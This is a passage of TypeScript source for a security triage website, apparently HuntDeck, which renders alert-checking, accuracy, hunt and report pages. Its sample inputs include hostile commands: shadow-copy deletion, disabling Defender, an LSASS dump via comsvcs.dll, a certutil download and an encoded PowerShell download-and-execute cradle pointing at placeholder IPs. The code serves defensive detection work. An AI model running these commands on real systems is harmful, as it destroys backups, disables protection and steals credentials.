import { ticket, triage } from '../triage/assess.ts'
import type { OpenDesk } from '../triage/desk.ts'
import { total, type Accuracy, type Counts } from '../triage/score.ts'
import type { Baseline } from '../triage/baseline.ts'
import { triageCard, type Seen } from './triage.ts'
import { plainTypography } from '../editorial/style.ts'
import { longDate, plural } from '../editorial/words.ts'
import { eventsFor, programOf } from '../engine/events.ts'
import { publishedFor, type Published } from '../engine/published.ts'
import type { Site } from '../pipeline/publish.ts'
import type { Query } from '../pipeline/kql.ts'
import { queryFile } from './queries.ts'
import { nextRules, type Suggestion } from '../checks/rules.ts'
import { isAlerting } from '../engine/verdict.ts'
import type { Category, Level, Outcome, Rule } from '../engine/types.ts'
import type { StoredBrief } from '../pipeline/briefs.ts'
import type { Attack, Hunt, Knowledge, ProgramNote } from '../pipeline/knowledge.ts'
import { isTracked, type Behaviour, type Stats } from '../pipeline/ledger.ts'
import type { ReportRecord } from '../pipeline/store.ts'
import { markdown, type Page } from './html.ts'
import { commandRow, hunting, resultCard, ruleRow, type Saved } from './result.ts'
import { escape, icon, LABEL, MEANING, ORDER, short, type Icon } from './text.ts'

export interface SiteData {
  desk: OpenDesk
  baseline: Baseline
  accuracy: Accuracy | undefined
  site: Site
  /** KQL by Sigma rule ID. */
  queries: Record<string, Query>
  /** Microsoft's own queries that can be tested. */
  microsoft: Published[]
  briefs: StoredBrief[]
  behaviours: Behaviour[]
  tracked: Behaviour[]
  reports: ReportRecord[]
  stats: Stats
  rules: readonly Rule[]
  knowledge: Knowledge
  attack: Attack
  hunts: Record<string, Hunt>
  picks: Record<string, string>
  commit: string
  since: (b: Behaviour) => string | undefined
  programs: Map<string, ProgramEntry>
}

const number = (n: number): string => n.toLocaleString('en-US')
const link = (href: string, text: string): string =>
  (/^https?:\/\//.test(href) ? `<a href="${escape(href)}" rel="noopener">${escape(text)}</a>` : escape(text))
const SEVERITY: Record<Level, number> = { critical: 4, high: 3, medium: 2, low: 1, informational: 0 }

const heading = (title: string, lede: string, extra = ''): string => `<div class="page-head"><div><h1>${title}</h1><p class="lede">${lede}</p></div>${extra}</div>`

/** Programs a behaviour starts, seen through any shell wrapped around them. */
export function programsOf(b: Behaviour): string[] {
  if (b.artifact.kind !== 'command') return b.artifact.kind === 'script' ? ['powershell.exe'] : []
  return [...new Set(eventsFor(b.artifact).filter(event => event.category === 'process_creation')
    .map(event => programOf(event.fields.CommandLine?.[0]?.text ?? '')).filter(Boolean)
    .map(name => (b.artifact.platform === 'windows' && !/\.\w{2,4}$/.test(name) ? `${name}.exe` : name)))]
}

/** Techniques named by the rules that match. A missed command has none. */
export const techniquesOf = (b: Behaviour): string[] => [...new Set(b.verdict.hits.flatMap(rule => rule.techniques))]

const savedItem = (b: Behaviour): Saved => ({ raw: b.artifact.raw, kind: b.artifact.kind, platform: b.artifact.platform, id: b.id, ...(b.artifact.program && { program: b.artifact.program }) })

export function commandList(items: Behaviour[], reason?: (b: Behaviour) => string): string {
  return `<ul class="commands">${items.map(b => commandRow({
    ...savedItem(b), id: b.id, outcome: b.verdict.outcome, source: b.reports[0]!.sourceName, date: b.firstReported, ...(reason && { reason: reason(b) }),
  }, '{root}')).join('')}</ul>`
}

function split(items: Behaviour[]): string {
  const counts = ORDER.map(outcome => [outcome, items.filter(b => b.verdict.outcome === outcome).length] as const).filter(([, n]) => n)
  return `<div class="split" role="img" aria-label="${counts.map(([o, n]) => `${n} ${LABEL[o].toLowerCase()}`).join(', ')}">${counts.map(([o, n]) => `<i class="v-${o} w${Math.max(1, Math.round(n / items.length * 40))}"></i>`).join('')}</div>`
}

const tally = (items: Behaviour[]): string => {
  const missed = items.filter(b => b.verdict.outcome === 'silent').length
  return `${items.length} ${plural(items.length, 'command')}, ${missed ? `${missed} missed` : 'none missed'}`
}

function briefCards(briefs: StoredBrief[]): string {
  return `<ul class="rows">${briefs.map(brief => `<li><a href="{root}briefs/${brief.slug}/"><strong>${escape(brief.title)}</strong><span>${escape(brief.description)}</span></a><time class="meta" datetime="${brief.date}">${longDate(brief.date)}</time></li>`).join('')}</ul>`
}

/** The four questions, on every page that answers one. */
const modes = (current: string): string => `<nav class="modes" aria-label="What to check">${([
  ['check/', 'check', 'A command', 'Would a rule catch it?'], ['logs/', 'logs', 'My logs', 'Is something bad in here?'],
  ['my-rules/', 'own', 'My rules', 'What do they miss?'], ['logging/', 'logging', 'My logging', 'What can I even see?'],
] as [string, Icon, string, string][]).map(([href, name, title, text]) => `<a href="{root}${href}"${href === current ? ' aria-current="page"' : ''}>${icon(name)}<span><strong>${title}</strong><small>${text}</small></span></a>`).join('')}</nav>`

const checker = (rows: number, value: string): string => `<div class="checker">
<label class="visually-hidden" for="input">Commands to check</label>
<textarea id="input" rows="${rows}" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="Paste a command, or a whole threat report">${escape(value)}</textarea>
<div class="checker-bar"><button id="run" type="button" class="primary">Check</button><label class="ghost file">Open a file<input type="file" id="file" accept=".txt,.md,.log,.csv,.ps1,.bat,.sh,.json,.html"></label><span class="meta" id="status" role="status">Runs in your browser. Nothing you paste is sent anywhere.</span></div>
</div>
<div class="examples"><span class="meta">Try one:</span>${EXAMPLES.map(([name, text]) => `<button type="button" class="chip" data-example="${escape(text)}">${name}</button>`).join('')}</div>`

const EXAMPLES: [string, string][] = [
  ['Delete backups', 'vssadmin.exe delete shadows /all /quiet'],
  ['Turn off Defender', 'reg add "HKLM\\System\\CurrentControlSet\\Services\\WdFilter" /v "Start" /t REG_DWORD /d "4" /f'],
  ['Steal passwords', 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Windows\\Temp\\l.dmp full'],
  ['Open a tunnel', 'ssh -N -D 1080 user1@203.0.113.51 -p 1080'],
  ['Everyday command', 'ping.exe 10.0.0.5'],
]

/** One box for one alert, on the home page and on its own page. */
const desk = (command: string, parent: string): string => `<div class="checker">
<label class="visually-hidden" for="input">Command line or alert</label>
<textarea id="input" rows="3" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="Paste a command, an alert, or drop a CSV or JSON export of the hour around it">${escape(command)}</textarea>
<label class="parent" for="parent"><span>Started by</span><input id="parent" value="${escape(parent)}" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="Optional, for example winword.exe"></label>
<div class="checker-bar"><button id="run" type="button" class="primary">Check</button><label class="ghost file">Open a log export<input type="file" id="file" accept=".csv,.tsv,.json,.jsonl,.ndjson,.txt,.log"></label><span class="meta" id="status" role="status">Runs in your browser. Nothing you paste is sent anywhere.</span></div>
</div>
<div class="examples"><span class="meta">Try one:</span><button type="button" class="chip strong" id="sample">A recorded break-in</button>${ALERTS.map(([name, text, started]) => `<button type="button" class="chip" data-example="${escape(text)}"${started ? ` data-parent="${escape(started)}"` : ''}>${name}</button>`).join('')}</div>`

const ALERTS: [name: string, command: string, parent?: string][] = [
  ['Download with certutil', 'certutil.exe -urlcache -split -f http://203.0.113.9/update.exe C:\\Users\\Public\\update.exe', 'cmd.exe'],
  ['Hidden PowerShell', 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA5AC8AYQAnACkA'],
  ['Web server runs whoami', 'cmd.exe /c whoami', 'w3wp.exe'],
  ['Software install', 'msiexec.exe /i "C:\\Windows\\ccmcache\\1a\\7z2301-x64.msi" /qn /norestart', 'CcmExec.exe'],
  ['Everyday command', 'ping.exe 10.0.0.5'],
]

/** The first example, answered at build time, so the page shows a result before anything loads. */
function sampleCard({ desk: at, commit }: SiteData): string {
  const [, command, parent = ''] = ALERTS[0]!
  const result = triage({ kind: 'command', platform: 'windows', raw: command, program: 'certutil.exe' }, at, parent)
  const seen = (id: string): Seen | undefined => {
    const item = at.item(id)
    return item && { id, text: item.text, title: item.titles[0]!, url: item.reports[0]!, source: item.source, date: item.firstReported, more: item.reports.length - 1 }
  }
  return triageCard(result, { root: '{root}', commit, seen, note: at.notes.programs['certutil.exe'], text: ticket(result, at.reportsOf, commit, new Date().toISOString().slice(0, 10)) })
}

const percent = (n: number, counts: Counts, digits = 0): string => `${(n / total(counts) * 100).toFixed(digits)}%`

function accuracyPage({ accuracy, baseline }: SiteData): Page[] {
  // Missing until the first measurement, which itself needs a build.
  if (!accuracy?.recordings) return []
  const { normal, attacks, machines, recordings } = accuracy
  const row = (name: string, counts: Counts): string => `<tr><th scope="row">${escape(name)}</th><td>${number(total(counts))}</td>${(['normal', 'unknown', 'check', 'serious'] as const).map(level => `<td>${percent(counts[level], counts, 1)}</td>`).join('')}</tr>`
  return [{
    path: 'accuracy/', title: 'How often it is right', description: 'Measured on seven normal Windows machines and on commands from real break-ins.',
    body: `${heading('How often it is right', 'Most tools ask you to trust them. These numbers are measured again on every change, and a code change that takes them past a fixed limit fails its tests.')}
<div class="stats">${([[percent(normal.normal, normal), 'of commands from a normal machine are recognized as normal'], [percent(normal.serious, normal, 2), 'of commands from a normal machine are called serious by mistake'], [percent(attacks.serious + attacks.check, attacks), 'of commands from real break-ins are flagged'], [percent(attacks.normal, attacks, 1), 'of commands from real break-ins are called normal by mistake']] as const).map(([n, text]) => `<div class="stat"><b>${n}</b><span>${text}</span></div>`).join('')}</div>
<section><h2>The full result</h2><div class="table"><table><thead><tr><th scope="col">Tested on</th><th scope="col">Commands</th><th scope="col">Normal</th><th scope="col">No evidence</th><th scope="col">Check</th><th scope="col">Serious</th></tr></thead><tbody>${machines.map(machine => row(`Normal machine: ${machine.name}`, machine.counts)).join('')}${row('All normal machines', normal)}${row('Commands from break-ins', attacks)}${row('Recorded attacks, whole log', recordings)}</tbody></table></div><p class="meta">Measured on ${longDate(accuracy.measured)}.</p></section>
<section><h2>How it is measured</h2><ul>
<li><strong>Normal activity</strong> comes from <a href="https://github.com/NextronSystems/evtx-baseline">evtx-baseline</a>, process logs of ${baseline.machines.length} clean Windows installations with ${number(baseline.starts)} process starts. People donated them so that rule writers can find false alarms.</li>
<li><strong>Each machine is judged without its own data.</strong> The picture of normal comes from the other ${baseline.machines.length - 1} machines, as it would for your computers.</li>
<li><strong>Each attacker command is judged without its own reports.</strong> Otherwise every one of them would match itself.</li>
<li><strong>Whole logs</strong> come from <a href="https://github.com/OTRF/Security-Datasets">Security-Datasets</a>, ${total(recordings)} attack techniques that researchers simulated and recorded, with whatever else the computer was doing. A log counts as flagged when at least one process in it is.</li></ul></section>
<section><h2>What the numbers do not say</h2><ul>
<li>Seven machines are few. Several are fresh installations on which people installed common software. Your company runs programs that none of them had, so expect more answers of "No evidence".</li>
<li>The attacker commands come from published reports. Writers pick the telling ones, so real attacks also contain duller commands.</li>
<li>In ${total(recordings) - recordings.serious - recordings.check} of the ${total(recordings)} recorded attacks no process is flagged. In many of them the technique runs inside a program that was already open, so it leaves no process event. In others there is a trace that HuntDeck does not flag, such as an unknown program started from the download folder.</li>
<li>Many public rules were written after these reports. That helps the result for old attacks, and a new technique will do worse.</li>
<li>Only Windows commands are measured. There is no picture of normal for Linux or macOS yet.</li></ul>
<p>You can repeat the measurement with <code>npm run measure</code>. The <a href="https://github.com/cybrintl/huntdeck/blob/main/src/cli/measure.ts">code</a> and the <a href="https://github.com/cybrintl/huntdeck/tree/main/data">data</a> are public.</p></section>`,
  }]
}

const promise = 'Paste a command from an alert, or the log around it. See what is normal, what attackers have done before, and what to check next. Then copy the answer into your ticket.'

function triagePage(data: SiteData): Page {
  const { stats, rules } = data
  return {
    path: 'triage/', title: 'Check an alert', script: 'triage.js', description: promise,
    body: `${heading('Check an alert', promise)}
${desk('', '')}
<section id="output" aria-live="polite"></section>
<section><h2>What you decided before</h2><p>Most alerts come back. Save your answer once and HuntDeck shows it the next time the same program runs the same command. It stays in this browser. To share it, save the file and send it to a colleague.</p><div id="memory"></div></section>
<section><h2>Where the answer comes from</h2><ul>
<li><strong>Real attacks.</strong> ${number(stats.behaviours)} commands from ${stats.reports} public reports. "Same command" means that only names, addresses or numbers differ.</li>
<li><strong>Normal machines.</strong> ${number(data.baseline.starts)} process starts from ${data.baseline.machines.length} healthy Windows machines. They show which commands, folders and parent programs are ordinary.</li>
<li><strong>Public rules.</strong> ${number(rules.length)} Sigma rules and the KQL that Microsoft publishes, evaluated against this exact command.</li>
<li><strong>Notes.</strong> ${data.desk.parts.length} short explanations of command options, kept in <a href="https://github.com/cybrintl/huntdeck/blob/main/knowledge/parts.yml">one public file</a>. A correction is welcome.</li></ul>
<p>Fixed rules add these up. No AI model sees your command, and the same input always gives the same answer. It never says that a command is safe, because the text alone cannot show that. See <a href="{root}accuracy/">how often it is right</a>.</p></section>`,
  }
}

function home(data: SiteData): Page {
  const { stats, briefs, reports, hunts, rules, queries } = data
  const roles: [title: string, text: string, links: [href: string, text: string][]][] = [
    ['I answer alerts', 'Decide faster, and leave a note that others can follow.', [['triage/', 'Check an alert'], ['connect/', 'Right-click in your SIEM'], ['logs/', 'Check a log export'], ['toolbox/', 'Decode text']]],
    ['I hunt', 'Look for what no rule reports.', [['hunts/', `${Object.keys(hunts).length} ready-made hunts`], ['behaviors/?outcome=silent', `${stats.outcomes.silent} attacks that public rules miss`], ['programs/', 'How attackers use a tool'], ['list/', 'My hunt list']]],
    ['I write detections', 'Find the holes, then fill them.', [['my-rules/', 'Test my KQL or Sigma'], ['check/', 'Would a rule catch this?'], ['rules/', `${number(Object.keys(queries).length)} rules as tested KQL`], ['logging/', 'What my logs cannot show']]],
  ]
  return {
    path: '', title: 'HuntDeck', script: 'triage.js', description: promise,
    body: `<section class="hero"><h1>Attack, or just Windows being Windows?</h1>
<p class="lede">${promise} Free, no account, and nothing leaves your browser.</p>
${desk(ALERTS[0]![1], ALERTS[0]![2]!)}</section>
<section id="output" aria-live="polite">${sampleCard(data)}</section>

${data.accuracy ? `<section><h2>Measured, not promised</h2><p>HuntDeck knows both sides: what attackers ran in ${stats.reports} reported break-ins, and what ${data.baseline.machines.length} healthy Windows machines run all day.</p><div class="stats">${([[percent(data.accuracy.normal.normal, data.accuracy.normal), 'of normal commands recognized as normal'], [percent(data.accuracy.normal.serious, data.accuracy.normal, 2), 'of normal commands called serious by mistake'], [percent(data.accuracy.attacks.serious + data.accuracy.attacks.check, data.accuracy.attacks), 'of attacker commands flagged']] as const).map(([n, text]) => `<a class="stat" href="{root}accuracy/"><b>${n}</b><span>${text}</span></a>`).join('')}</div><p><a class="more-link" href="{root}accuracy/">How this is measured, and its limits${icon('arrow')}</a></p></section>` : ''}

<section class="card strip"><div><h2>Use it where you work</h2><p>Select a command in Defender, Sentinel, Splunk or Elastic, right-click and choose "Check with HuntDeck". The browser extension is a few lines of code and cannot read your pages.</p></div><a class="button" href="{root}connect/">Set it up</a></section>

<section><h2>What do you do?</h2><div class="cards">${roles.map(([title, text, links]) => `<div class="card role"><h3>${title}</h3><p>${text}</p><ul>${links.map(([href, name]) => `<li><a href="{root}${href}">${name}${icon('arrow')}</a></li>`).join('')}</ul></div>`).join('')}</div></section>

<section><h2>What it knows</h2><div class="stats">${([
  [stats.behaviours, 'commands that attackers ran', 'behaviors/'], [stats.reports, 'public threat reports, read daily', 'reports/'],
  [rules.length, 'public Sigma rules', 'rules/'], [stats.outcomes.silent, 'attacker commands that none of them match', 'behaviors/?outcome=silent'],
] as [number, string, string][]).map(([n, text, href]) => `<a class="stat" href="{root}${href}"><b>${number(n)}</b><span>${text}</span></a>`).join('')}</div></section>

<section class="two"><div><h2>From the blog</h2>${briefCards(briefs.slice(0, 3))}</div><div><h2>New reports</h2>${reportRows([...reports].sort((a, b) => b.published.localeCompare(a.published)).slice(0, 4), data)}</div></section>`,
  }
}

function reportRows(reports: ReportRecord[], data: SiteData): string {
  return `<ul class="rows">${reports.map(report => `<li data-row><a href="{root}reports/${report.id}/"><strong>${escape(plainTypography(report.title))}</strong><span>${escape(report.sourceName)}. ${tally(ownCommands(report, data))}</span></a><time class="meta" datetime="${report.published}">${longDate(report.published)}</time></li>`).join('')}</ul>`
}

const byReport = new WeakMap<Behaviour[], Map<ReportRecord, Behaviour[]>>()
function ownCommands(report: ReportRecord, { tracked }: SiteData): Behaviour[] {
  let index = byReport.get(tracked)
  if (!index) {
    byReport.set(tracked, index = new Map())
    for (const b of tracked) for (const source of new Set(b.reports)) index.set(source, [...index.get(source) ?? [], b])
  }
  return index.get(report) ?? []
}

const finder = (placeholder: string): string =>
  `<label class="visually-hidden" for="filter">Filter</label><input id="filter" class="filter" type="search" placeholder="${placeholder}" autocomplete="off" hidden>`

function behaviourPage(b: Behaviour, data: SiteData): Page {
  const { verdict, artifact } = b
  const { knowledge, commit, attack } = data
  const programs = programsOf(b)
  const microsoft = publishedFor(artifact, data.microsoft)
  const others = b.related.filter(item => !microsoft.some(query => query.url === item.url))
  const techniques = techniquesOf(b)
  const since = data.since(b)
  const names = { elastic: 'Elastic', splunk: 'Splunk', hearth: 'HEARTH', microsoft: 'Microsoft KQL' }
  const label = programs.at(-1)?.replace(/\.exe$/, '') ?? { registry: 'Registry key', pipe: 'Named pipe', script: 'PowerShell', file: 'File', command: 'Command' }[artifact.kind]
  const title = `${LABEL[verdict.outcome]}: ${short(artifact.raw, 64)}`
  const facts: [string, string][] = [
    ['First reported', longDate(b.firstReported)],
    ['Seen in', `${b.reports.length} ${plural(b.reports.length, 'report')}`],
    ['Platform', { windows: 'Windows', linux: 'Linux', macos: 'macOS' }[artifact.platform]],
    ...(programs.length ? [['Program', programs.map(name => (data.programs.has(name) ? `<a href="{root}programs/${slug(name)}/">${escape(name)}</a>` : escape(name))).join(', ')] as [string, string]] : []),
    ...(techniques.length ? [['ATT&amp;CK', techniques.slice(0, 5).map(id => `<a href="{root}techniques/${id.slice(0, 5)}/" title="${escape(attack.techniques[id]?.name ?? '')}">${id}</a>`).join(', ')] as [string, string]] : []),
    ...(since ? [['Result since', longDate(since)] as [string, string]] : []),
  ]
  return {
    path: `behaviors/${b.id}/`, title,
    description: `${MEANING[verdict.outcome]} First reported by ${b.reports[0]!.sourceName} on ${longDate(b.firstReported)}.`,
    body: `<p class="crumbs"><a href="{root}behaviors/">Attack library</a> / ${escape(label)}</p>
<h1 class="visually-hidden">${escape(title)}</h1>
<div class="columns"><div>
${resultCard(artifact, verdict, { commit, note: knowledge.program(artifact), telemetry: knowledge.telemetry(artifact), full: true, kql: true, id: b.id, microsoft })}
${verdict.near.length > 1 && !verdict.hits.length ? `<details class="more"><summary>Other rules that come close</summary><ul class="rules">${verdict.near.slice(1).map(rule => ruleRow(rule, commit)).join('')}</ul></details>` : ''}
${others.length ? `<h2>Other published detections and hunts</h2><p class="meta">Found by searching for the same program and argument. HuntDeck does not test these.</p><ul class="links">${others.map(item => `<li><span class="tag">${names[item.source]}</span>${link(item.url, plainTypography(item.title))}</li>`).join('')}</ul>` : ''}
</div><aside><dl class="facts">${facts.map(([name, value]) => `<dt>${name}</dt><dd>${value}</dd>`).join('')}</dl>
<h2>Reported in</h2><ul class="links">${b.reports.map(report => `<li><a href="{root}reports/${report.id}/">${escape(plainTypography(report.title))}</a><span class="meta">${escape(report.sourceName)}, ${longDate(report.published)}</span></li>`).join('')}</ul></aside></div>`,
  }
}

function reportPage(report: ReportRecord, data: SiteData): Page {
  const tracked = ownCommands(report, data)
  const files = data.behaviours.filter(b => !isTracked(b.artifact) && b.reports.includes(report))
  const title = plainTypography(report.title)
  return {
    path: `reports/${report.id}/`, title, description: `${tracked.length} commands taken from this ${report.sourceName} report and tested against public detection rules.`,
    body: `<p class="crumbs"><a href="{root}reports/">Threat reports</a> / ${escape(report.sourceName)}</p>
<h1>${escape(title)}</h1><p class="lede">${escape(report.sourceName)}, ${longDate(report.published)}. ${link(report.url, 'Read the original report')}.</p>
${tracked.length ? `<h2>${tally(tracked)}</h2>${split(tracked)}<div class="actions">${addAll(tracked.filter(b => b.verdict.outcome === 'silent' || b.verdict.outcome === 'depends').slice(0, 20), 'Add the missed ones to my hunt list')}</div>${commandList(tracked)}` : ''}
${report.queries.length ? `<h2>Queries in the report</h2><p>Written by the publisher and available in the original.</p><ul>${report.queries.map(query => `<li>${query.language}: ${escape(plainTypography(query.title))}</li>`).join('')}</ul>` : ''}
${files.length ? `<h2>Files mentioned</h2><ul class="plain">${files.slice(0, 40).map(b => `<li><code>${escape(b.artifact.raw)}</code></li>`).join('')}</ul>` : ''}
${report.cves.length ? `<h2>Vulnerabilities mentioned</h2><p>${report.cves.slice(0, 40).map(cve => link(`https://nvd.nist.gov/vuln/detail/${cve}`, cve)).join(', ')}</p>` : ''}`,
  }
}

const addAll = (items: Behaviour[], text: string): string =>
  (items.length ? `<button type="button" class="primary" data-add="${escape(JSON.stringify(items.map(savedItem)))}">${icon('plus')}<span>${text}</span></button>` : '')

/** `curl.exe` and the Unix `curl` are different programs, so they get different pages. */
export const slug = (name: string): string => (/\.\w{2,4}$/.test(name) ? name : `${name}-unix`).toLowerCase().replace(/\.exe$/, '').replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '')

export interface ProgramEntry { name: string; note?: ProgramNote | undefined; items: Behaviour[] }

/** Programs with a note, or seen often enough to say something about. */
export function collectPrograms(tracked: Behaviour[], knowledge: Knowledge): Map<string, ProgramEntry> {
  const found = new Map<string, ProgramEntry>()
  for (const b of tracked) {
    for (const name of programsOf(b)) {
      const entry = found.get(name) ?? { name, note: knowledge.program({ ...b.artifact, program: name }), items: [] }
      entry.items.push(b)
      found.set(name, entry)
    }
  }
  const known = /^(?:adfind|cipher|find|tasklist|whoami|nmap|procdump64|nslookup|xcopy|robocopy|cloudflared|ipconfig|systeminfo|quser|ping|dsquery|sharphound|plink|gpupdate|wusa|fsutil|hostname|arp|route|netstat|sc|cmdkey|runas|diskshadow|esentutl|expand|dism|winrs|mimikatz|anydesk|nc|ncat)(?:\.exe)?$/
  return new Map([...found].filter(([name, entry]) => entry.note || (known.test(name) && entry.items.length > 1))
    .sort(([, a], [, b]) => b.items.length - a.items.length))
}

function programPages(data: SiteData): Page[] {
  const entries = [...data.programs.values()]
  return [{
    path: 'programs/', title: 'Attacker tools', script: 'filter.js', wide: true,
    description: 'The programs attackers use most, what normal use looks like and what to look for.',
    body: `${heading('Attacker tools', 'Most of these are ordinary programs that ship with the computer. The trick is telling normal use from an attack.', finder('Filter tools'))}
<div class="cards tools">${entries.map(({ name, note, items }) => `<a class="card" data-row href="{root}programs/${slug(name)}/"><strong>${escape(name)}</strong>${note ? `<span class="clamp">${escape(note.odd)}</span>` : ''}${split(items)}<em>${tally(items)}</em></a>`).join('')}</div>`,
  }, ...entries.map(({ name, note, items }): Page => {
    const rules = new Map<string, { rule: Behaviour['verdict']['hits'][number]; n: number }>()
    for (const b of items) for (const rule of b.verdict.hits) rules.set(rule.id, { rule, n: (rules.get(rule.id)?.n ?? 0) + 1 })
    const top = [...rules.values()].sort((a, b) => b.n - a.n || SEVERITY[b.rule.level] - SEVERITY[a.rule.level]).slice(0, 8)
    return {
      path: `programs/${slug(name)}/`, title: `${name}: how attackers use it`,
      description: note ? note.odd.slice(0, 155) : `${items.length} attacker commands that use ${name}.`,
      body: `<p class="crumbs"><a href="{root}programs/">Attacker tools</a> / ${escape(name)}</p>
${heading(escape(name), `Attackers ran it in ${items.length} of the commands collected here${/\.\w{2,4}$/.test(name) ? '' : ', on Linux or macOS'}.`)}${split(items)}
${note ? `<div class="card">${hunting(note, data.knowledge.telemetry(items[0]!.artifact))}<p>${link(note.ref, 'Program documentation')}</p></div>` : ''}
<h2>Commands attackers ran</h2>${commandList(items.slice(0, 40))}
${items.length > 40 ? `<p><a class="more-link" href="{root}behaviors/?q=${encodeURIComponent(name.replace(/\.exe$/, ''))}">Search all of them${icon('arrow')}</a></p>` : ''}
${top.length ? `<h2>Rules that catch it most often</h2><ul class="rules boxed">${top.map(({ rule, n }) => ruleRow(rule, data.commit, `Catches ${n} of these commands.`)).join('')}</ul>` : ''}`,
    }
  })]
}

const firstRules = ({ tracked, rules }: SiteData): Suggestion[] =>
  nextRules(tracked.map(b => ({ id: b.id, artifact: b.artifact, outcome: b.verdict.outcome, rules: b.verdict.hits.map(rule => rule.id) })), new Set(), new Set(rules.filter(isAlerting).map(rule => rule.id)), 25)

/** The commands of a hunt, and the queries that find most of them. */
function huntItems(data: SiteData, match: string): { items: Behaviour[]; queries: { id: string; n: number }[] } {
  const pattern = new RegExp(match, 'i')
  const items = data.tracked.filter(b => pattern.test(b.artifact.raw) && !['routine', 'inconclusive'].includes(b.verdict.outcome))
  const count = new Map<string, number>()
  for (const b of items) for (const rule of b.verdict.hits) if (data.queries[rule.id]) count.set(rule.id, (count.get(rule.id) ?? 0) + 1)
  return { items, queries: [...count].map(([id, n]) => ({ id, n })).sort((a, b) => b.n - a.n || a.id.localeCompare(b.id)).slice(0, 12) }
}

/** Ready-to-download sets of KQL. */
export function queryFiles(data: SiteData): { path: string; text: string }[] {
  const { queries, commit, hunts } = data
  const pick = (ids: string[]): Query[] => ids.flatMap(id => (queries[id] ? [queries[id]] : []))
  const first = firstRules(data).map(item => item.id)
  const missed = (n: number): string[] => (n ? [`${n} commands in this hunt match no public Sigma rule, so no query here finds them. The page lists them.`] : [])
  return [
    { path: 'kql/first-25.kql', text: queryFile('The 25 public rules to switch on first', pick(first), commit, first.length > pick(first).length ? [`${first.length - pick(first).length} of the ${first.length} rules have no KQL version and are left out.`] : []) },
    ...Object.entries(hunts).flatMap(([id, hunt]) => {
      const { items, queries: found } = huntItems(data, hunt.match)
      return found.length ? [{ path: `hunts/${id}/queries.kql`, text: queryFile(hunt.title, pick(found.map(item => item.id)), commit, missed(items.filter(b => b.verdict.outcome === 'silent').length)) }] : []
    }),
  ]
}

function huntPages(data: SiteData): Page[] {
  const ruleById = new Map(data.rules.map(rule => [rule.id, rule]))
  const entries = Object.entries(data.hunts).map(([id, hunt]) => {
    const { items, queries } = huntItems(data, hunt.match)
    const group = (outcome: Outcome, max: number) => {
      const used = new Map<string, number>()
      return items.filter(b => b.verdict.outcome === outcome).filter(b => {
        const key = programsOf(b).at(-1) ?? b.artifact.kind
        used.set(key, (used.get(key) ?? 0) + 1)
        return used.get(key)! <= 3
      }).slice(0, max)
    }
    // The log sources of the system most of these commands ran on.
    const on = (b: Behaviour): number => items.filter(other => other.artifact.platform === b.artifact.platform && other.artifact.kind === b.artifact.kind).length
    const usual = items.reduce<Behaviour | undefined>((best, b) => (!best || on(b) > on(best) ? b : best), undefined)
    return { id, hunt, items, usual, queries, missed: group('silent', 12), caught: [...group('depends', 3), ...group('weak', 3), ...group('fires', 8)] }
  })
  return [{
    path: 'hunts/', title: 'Ready-made hunts', wide: true, description: 'Step-by-step threat hunts built on commands from real attacks.',
    body: `${heading('Ready-made hunts', 'Each hunt is one question you can answer from your logs, with the steps and the real commands to search for. Pick one and give it an hour.')}
<div class="cards">${entries.map(({ id, hunt, items }) => `<a class="card hunt" href="{root}hunts/${id}/"><span class="tag">${escape(hunt.tactic)}</span><strong>${escape(hunt.title)}</strong><span>${escape(hunt.question)}</span>${split(items)}<em>${tally(items)}</em></a>`).join('')}</div>`,
  }, ...entries.map(({ id, hunt, items, usual, queries, missed, caught }): Page => ({
    path: `hunts/${id}/`, title: hunt.title, description: hunt.question,
    body: `<p class="crumbs"><a href="{root}hunts/">Ready-made hunts</a> / ${escape(hunt.tactic)}</p>
${heading(escape(hunt.title), escape(hunt.question))}
<div class="columns"><div>
<div class="card"><h2>Why it matters</h2><p>${escape(hunt.why)}</p><h2>Steps</h2><ol class="numbered">${hunt.steps.map(step => `<li>${escape(step)}</li>`).join('')}</ol>
<div class="actions">${addAll([...missed, ...caught].slice(0, 12), 'Add these commands to my hunt list')}${queries.length ? `<a class="ghost" href="{root}hunts/${id}/queries.kql" download>Download the KQL</a>` : ''}</div></div>
${queries.length ? `<h2>KQL to run in Microsoft Defender</h2><p>Published rules, converted to KQL. Each count is how many commands of this hunt the query finds.</p><ul class="rules boxed">${queries.slice(0, 6).map(item => ruleRow(ruleById.get(item.id)!, data.commit, `Finds ${item.n} of ${items.length}.`)).join('')}</ul>${queries.length > 6 ? `<p class="meta">The download has all ${queries.length}.</p>` : ''}` : ''}
${missed.length ? `<h2>Search for these yourself</h2><p>Attackers ran them, and no public Sigma rule finds them. Search for the text of the command.</p>${commandList(missed)}` : ''}
${caught.length ? `<h2>Check that your rules catch these</h2><p>Public rules exist. Make sure they are switched on, then see what they return.</p>${commandList(caught)}` : ''}
</div><aside><dl class="facts"><dt>Real commands</dt><dd>${items.length}</dd><dt>Missed by Sigma rules</dt><dd>${items.filter(b => b.verdict.outcome === 'silent').length}</dd><dt>Tactic</dt><dd>${escape(hunt.tactic)}</dd></dl>
${hunting(undefined, usual && data.knowledge.telemetry(usual.artifact))}</aside></div>`,
  }))]
}

function coveragePages(data: SiteData): Page[] {
  const { attack, rules, tracked, commit } = data
  const parent = (id: string): string => id.slice(0, 5)
  const ruleIndex = new Map<string, Rule[]>()
  for (const rule of rules) for (const id of new Set(rule.techniques.map(parent))) ruleIndex.set(id, [...ruleIndex.get(id) ?? [], rule])
  const seen = new Map<string, Behaviour[]>()
  for (const b of tracked) for (const id of new Set(techniquesOf(b).map(parent))) seen.set(id, [...seen.get(id) ?? [], b])
  const techniques = Object.entries(attack.techniques).filter(([id]) => !id.includes('.'))
  const heat = (n: number): number => (n === 0 ? 0 : n < 5 ? 1 : n < 20 ? 2 : n < 60 ? 3 : 4)
  const reach = techniques.filter(([id]) => ruleIndex.has(id))
  return [{
